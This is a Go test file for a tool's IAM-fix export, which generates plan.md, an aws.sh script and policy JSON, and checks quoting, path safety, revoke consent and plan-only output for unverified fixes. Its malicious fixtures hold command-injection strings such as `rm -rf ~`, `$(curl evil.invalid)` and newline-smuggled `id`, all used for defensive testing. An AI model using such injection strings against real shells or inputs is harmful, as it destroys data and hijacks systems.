package export

import (
	"bytes"
	"errors"
	"flag"
	"os"
	"path"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

var update = flag.Bool("update", false, "rewrite internal/export/testdata/*/*.golden")

// Synthetic documents and names only (111122223333 is the account of the
// fixtures).
const (
	broadDoc  = `{"Statement":[{"Action":["s3:GetObject","s3:PutObject"],"Effect":"Allow","Resource":["*"]}],"Version":"2012-10-17"}`
	narrowDoc = `{"Statement":[{"Action":["s3:GetObject"],"Effect":"Allow","Resource":["arn:aws:s3:::reports-bucket/*"]}],"Version":"2012-10-17"}`
	kmsDoc    = `{"Statement":[{"Action":["kms:Decrypt"],"Effect":"Allow","Resource":["*"]}],"Version":"2012-10-17"}`
)

func collected() time.Time { return time.Date(2026, 11, 30, 9, 15, 0, 0, time.UTC) }

// realistic: a snapshot fix verified on both levels, narrowing an inline
// policy of a role and one of a user.
func realistic() *Input {
	return &Input{
		Finding: Finding{
			Rule: "PATH-001", Title: "Workload identity reaches a restricted bucket", Fingerprint: "a1b2c3d4e5f60718",
			Severity: "high", Entry: "arn:aws:iam::111122223333:role/ci-runner", Jewel: "arn:aws:s3:::reports-bucket",
		},
		Fix: Fix{
			Strategy: "root-cause", VerifiedInMemory: true, VerifiedOnFiles: true,
			Changes: []Change{
				{Edge: "role/ci-runner -> s3:GetObject reports-bucket", Side: "identity", Kind: "narrow", Why: "Resource * covers the bucket"},
				{Edge: "user/report-bot -> kms:Decrypt", Side: "identity", Kind: "narrow", Why: "Resource * covers the key"},
			},
			Policies: []Policy{
				{OwnerKind: "role", OwnerName: "ci-runner", Account: "111122223333", Name: "reports-access", Before: broadDoc, After: narrowDoc},
				{OwnerKind: "user", OwnerName: "report-bot", Account: "111122223333", Name: "decrypt", Before: kmsDoc, After: narrowDoc},
			},
		},
		Source: Source{
			Label: "snapshot/aws", Collected: collected(), CollectedNote: "the modification time of manifest.json",
			Profile: "audit-admin", Region: "us-east-1",
		},
	}
}

// Malicious names: each tries to end a quote, a comment, a code span or a
// command, or to be read as a flag. IAM would refuse most of them; the
// export must not depend on that.
var (
	sep        = string(rune(0x2028))
	evilOwner  = `ci'; rm -rf ~; echo '`
	evilPolicy = "$(curl evil.invalid)`id`\"x\";\n--policy-name=other; reboot"
	evilUser   = "--flag"
	evilName   = "a\nb'c\"d`e$f;g" + sep + "h\\i ```j"
)

func malicious() *Input {
	in := realistic()
	in.Finding.Title = "Title\nrm -rf / `id` $(id) ```"
	in.Finding.Fingerprint = "fp'\n;id"
	in.Finding.Entry = "arn:aws:iam::111122223333:role/" + evilOwner
	in.Fix.Changes[0].Why = "why\r\n# not a comment\nid"
	in.Fix.Policies[0].OwnerName, in.Fix.Policies[0].Name = evilOwner, evilPolicy
	in.Fix.Policies[0].Account = "111122223333'$(id)"
	in.Fix.Policies[1].OwnerName, in.Fix.Policies[1].Name = evilUser, evilName
	in.Source.Label = "snap\n`id`"
	in.Source.CollectedNote = "note'\nid"
	in.Source.Profile, in.Source.Region = "p'; id; '", "us-east-1\nid"
	return in
}

func TestGolden(t *testing.T) {
	t.Parallel()
	live := realistic()
	live.Source = Source{Live: true, Label: "live AWS (profile audit-admin, regions us-east-1)", Collected: collected(), CollectedNote: "when darb serve scanned"}
	live.Fix.VerifiedOnFiles = false
	unverified := realistic()
	unverified.Fix.VerifiedOnFiles = false
	unverified.Fix.Reasons = []string{"finding a1b2c3d4e5f60718 still present after the rescan"}
	revoke := realistic()
	revoke.Fix.Policies[1].After = ""
	revoke.Fix.Changes[1].Kind = "revoke"
	revoke.AllowRevoke = true
	for name, in := range map[string]*Input{
		"realistic": realistic(), "malicious": malicious(), "live": live, "unverified": unverified, "revoke": revoke,
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			files, err := Build(in)
			if err != nil {
				t.Fatal(err)
			}
			dir := filepath.Join("testdata", name)
			if *update {
				if rerr := os.RemoveAll(dir); rerr != nil {
					t.Fatal(rerr)
				}
			}
			for _, f := range files {
				golden := filepath.Join(dir, filepath.FromSlash(f.Path)+".golden")
				if *update {
					if werr := os.MkdirAll(filepath.Dir(golden), 0o750); werr != nil {
						t.Fatal(werr)
					}
					if werr := os.WriteFile(golden, f.Data, 0o600); werr != nil {
						t.Fatal(werr)
					}
					continue
				}
				want, rerr := os.ReadFile(golden) //nolint:gosec // G304: a golden file of this package
				if rerr != nil {
					t.Fatal(rerr)
				}
				if !bytes.Equal(f.Data, want) {
					t.Errorf("%s differs from %s (go test ./internal/export -update)\n--- got:\n%s", f.Path, golden, f.Data)
				}
			}
			var n int
			err = filepath.WalkDir(dir, func(_ string, d os.DirEntry, err error) error {
				if err == nil && !d.IsDir() {
					n++
				}
				return err
			})
			if err != nil || n != len(files) {
				t.Errorf("%s holds %d files, the export %d (%v)", dir, n, len(files), err)
			}
		})
	}
}

// Every path is local, slash-separated, unique, and in the export's own
// folders, whatever the names.
func TestPathsAreLocal(t *testing.T) {
	t.Parallel()
	for _, in := range []*Input{realistic(), malicious()} {
		files, err := Build(in)
		if err != nil {
			t.Fatal(err)
		}
		seen := map[string]bool{}
		for _, f := range files {
			p := f.Path
			ok := p == "plan.md" || p == "aws.sh" ||
				(path.Dir(p) == "before" || path.Dir(p) == "policies") && strings.HasSuffix(p, ".json")
			if !ok || seen[p] || !filepath.IsLocal(p) || path.Clean(p) != p || strings.ContainsAny(p, "\\:'\"`$; \n") {
				t.Errorf("path %q", p)
			}
			seen[p] = true
		}
	}
}

func TestRevokeNeedsTheTick(t *testing.T) {
	t.Parallel()
	deleted := realistic()
	deleted.Fix.Policies[1].After = ""
	revoked := realistic()
	revoked.Fix.Changes[0].Kind = "revoke"
	for name, in := range map[string]*Input{"a policy deleted": deleted, "a revoke": revoked} {
		if _, err := Build(in); !errors.Is(err, ErrRevoke) {
			t.Errorf("%s, no tick: %v, want ErrRevoke", name, err)
		}
		in.AllowRevoke = true
		if _, err := Build(in); err != nil {
			t.Errorf("%s, with the tick: %v", name, err)
		}
	}
	files, err := Build(deleted)
	if err != nil {
		t.Fatal(err)
	}
	script := string(fileOf(t, files, "aws.sh"))
	if n := strings.Count(script, "delete-"); n != 1 {
		t.Errorf("aws.sh holds %d deletes, want the one confirmed:\n%s", n, script)
	}
}

// Without a revoke there is no delete, and never --force.
func TestNoDeleteWithoutARevoke(t *testing.T) {
	t.Parallel()
	for _, in := range []*Input{realistic(), malicious()} {
		files, err := Build(in)
		if err != nil {
			t.Fatal(err)
		}
		for _, f := range files {
			if f.Path != "aws.sh" && f.Path != "plan.md" {
				continue
			}
			for _, bad := range []string{"delete-", "--force", "detach-", "remove-"} {
				if strings.Contains(string(f.Data), bad) {
					t.Errorf("%s holds %q", f.Path, bad)
				}
			}
		}
	}
}

// A fix not verified on both levels (or on level 1 for a live scan), or
// that holds a TODO, gets plan.md only: no command.
func TestUnverifiedIsPlanOnly(t *testing.T) {
	t.Parallel()
	notMemory := realistic()
	notMemory.Fix.VerifiedInMemory = false
	notFiles := realistic()
	notFiles.Fix.VerifiedOnFiles = false
	liveNotMemory := realistic()
	liveNotMemory.Source.Live, liveNotMemory.Fix.VerifiedInMemory = true, false
	todo := realistic()
	todo.Fix.TODO = []string{"the trust policy of role ci-runner: replace it by hand"}
	for name, in := range map[string]*Input{
		"not level 1": notMemory, "not level 2": notFiles, "live, not level 1": liveNotMemory, "a TODO": todo,
	} {
		files, err := Build(in)
		if err != nil {
			t.Fatal(name, err)
		}
		if len(files) != 1 || files[0].Path != "plan.md" {
			t.Errorf("%s: %d files, want plan.md only", name, len(files))
		}
		// No aws.sh and no before/: plan.md names neither.
		for _, s := range []string{"aws.sh", "before/", "Verified in darb's model and on the patched snapshot"} {
			if strings.Contains(string(files[0].Data), s) {
				t.Errorf("%s: plan.md says %q:\n%s", name, s, files[0].Data)
			}
		}
	}
	live := realistic()
	live.Source.Live, live.Fix.VerifiedOnFiles = true, false
	files, err := Build(live)
	if err != nil {
		t.Fatal(err)
	}
	if script := string(fileOf(t, files, "aws.sh")); !strings.Contains(script, "Verified in darb's model only") {
		t.Errorf("a live aws.sh does not say it is verified in darb's model only:\n%s", script)
	}
}

func TestRefusesWhatItCannotCheck(t *testing.T) {
	t.Parallel()
	for name, edit := range map[string]func(*Policy){
		"a trust policy":        func(p *Policy) { p.OwnerKind = "trust" },
		"no owner":              func(p *Policy) { p.OwnerName = "" },
		"no before":             func(p *Policy) { p.Before = "" },
		"a before not JSON":     func(p *Policy) { p.Before = "not json" },
		"an after not object":   func(p *Policy) { p.After = `["x"]` },
		"a kind with a space":   func(p *Policy) { p.OwnerKind = "role x" },
		"a kind that is a flag": func(p *Policy) { p.OwnerKind = "--role" },
	} {
		in := realistic()
		edit(&in.Fix.Policies[0])
		if _, err := Build(in); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
	if _, err := Build(&Input{}); !errors.Is(err, ErrNothing) {
		t.Errorf("an empty fix: %v, want ErrNothing", err)
	}
}

// The jq program goes into single quotes: it must hold none.
func TestNormProgramHasNoSingleQuote(t *testing.T) {
	t.Parallel()
	if strings.Contains(normProgram, "'") {
		t.Fatal("normProgram holds a single quote")
	}
}

// Each file says what it is built on, first: the source, the time, and
// to check before/.
func TestHeaderSaysTheData(t *testing.T) {
	t.Parallel()
	files, err := Build(realistic())
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{"plan.md", "aws.sh"} {
		head := string(fileOf(t, files, p))[:600]
		for _, want := range []string{"snapshot", "2026-11-30T09:15:00Z", "the modification time of manifest.json", "matches before/"} {
			if !strings.Contains(head, want) {
				t.Errorf("%s does not start with %q:\n%s", p, want, head)
			}
		}
	}
	script := string(fileOf(t, files, "aws.sh"))
	if !strings.HasPrefix(script, "#!/usr/bin/env bash\n") || !strings.Contains(script, "\nset -euo pipefail\n") {
		t.Errorf("aws.sh does not start with bash and set -euo pipefail:\n%s", script)
	}
	if i, j := strings.Index(script, "set -euo pipefail"), strings.Index(script, "aws iam"); i < 0 || j < i {
		t.Errorf("set -euo pipefail is not before the first command")
	}
}

func fileOf(t *testing.T, files []File, p string) []byte {
	t.Helper()
	for _, f := range files {
		if f.Path == p {
			return f.Data
		}
	}
	t.Fatalf("no %s in the export", p)
	return nil
}

// Describe says which steps have commands and which are by hand, as
// plan.md does.
func TestDescribe(t *testing.T) {
	t.Parallel()
	o, err := Describe(realistic())
	if err != nil {
		t.Fatal(err)
	}
	if !o.Scripted || len(o.Commands) != 2 || len(o.Manual) != 0 || o.Revokes {
		t.Errorf("realistic: %+v", o)
	}
	// Each command as a code and its names, worded as aws.sh says it.
	in := realistic()
	for i, c := range o.Commands {
		p := in.Fix.Policies[i]
		if c.Code != StepReplace || c.Kind != p.OwnerKind || c.Principal != p.OwnerName || c.Policy != p.Name ||
			c.Account != p.Account || c.Why != "" || c.Text != "" {
			t.Errorf("command %d: %+v", i, c)
		}
	}
	todo := realistic()
	todo.Fix.TODO = []string{"the trust policy of role ci-runner: replace it by hand"}
	if o, err = Describe(todo); err != nil {
		t.Fatal(err)
	}
	if o.Scripted || len(o.Commands) != 0 || len(o.Manual) != 3 ||
		o.Manual[0] != (Step{Code: StepTodo, Text: todo.Fix.TODO[0]}) ||
		o.Manual[1].Code != StepReplace || o.Manual[1].Why != WhyNotWritten || o.Manual[2].Why != WhyNotWritten {
		t.Errorf("a TODO: %+v", o)
	}
	files, err := Build(todo)
	if err != nil {
		t.Fatal(err)
	}
	for i := range o.Manual {
		if w := o.Manual[i].Words(); !strings.Contains(string(files[0].Data), w) {
			t.Errorf("plan.md lacks the manual step %q", w)
		}
	}
	unverified := realistic()
	unverified.Fix.VerifiedOnFiles = false
	if o, err = Describe(unverified); err != nil || len(o.Manual) != 2 || o.Manual[0].Why != WhyNotOnSnapshot {
		t.Errorf("not verified on the snapshot: %+v, %v", o, err)
	}
	unverified.Fix.VerifiedInMemory = false
	if o, err = Describe(unverified); err != nil || len(o.Manual) != 2 || o.Manual[0].Why != WhyNotInModel {
		t.Errorf("not verified in the model: %+v, %v", o, err)
	}
	revoke := realistic()
	revoke.Fix.Policies[1].After = ""
	if o, err = Describe(revoke); err != nil || !o.Revokes || len(o.Commands) != 2 || o.Commands[1].Code != StepDelete {
		t.Errorf("a delete: %+v, %v (Describe outlines a revoke, it does not refuse it)", o, err)
	}
}
